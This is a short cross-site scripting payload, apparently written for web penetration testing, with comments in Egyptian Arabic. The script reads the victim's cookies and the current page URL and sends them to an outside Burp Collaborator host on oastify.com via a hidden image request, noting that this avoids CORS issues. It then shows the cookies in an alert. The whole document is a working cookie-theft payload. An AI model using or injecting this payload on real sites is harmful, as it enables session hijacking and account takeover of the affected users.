<script>
  (function () {
    var COLLAB = '3kouo7k37jxc3nn4hnaw64v5uw0rohc6.oastify.com';
    var cookies = document.cookie || '(no cookies)';

    // 1) تبع الكوكيز على collaborator كطلب صورة (مفيش مشاكل CORS وبيتبعت في الخلفية)
    new Image().src =
      'https://' + COLLAB +
      '/?c=' + encodeURIComponent(cookies) +
      '&u=' + encodeURIComponent(location.href) +
      '&t=' + Date.now();

    // 2) الأليرت
    alert('Cookies: ' + cookies);
  })();
</script>
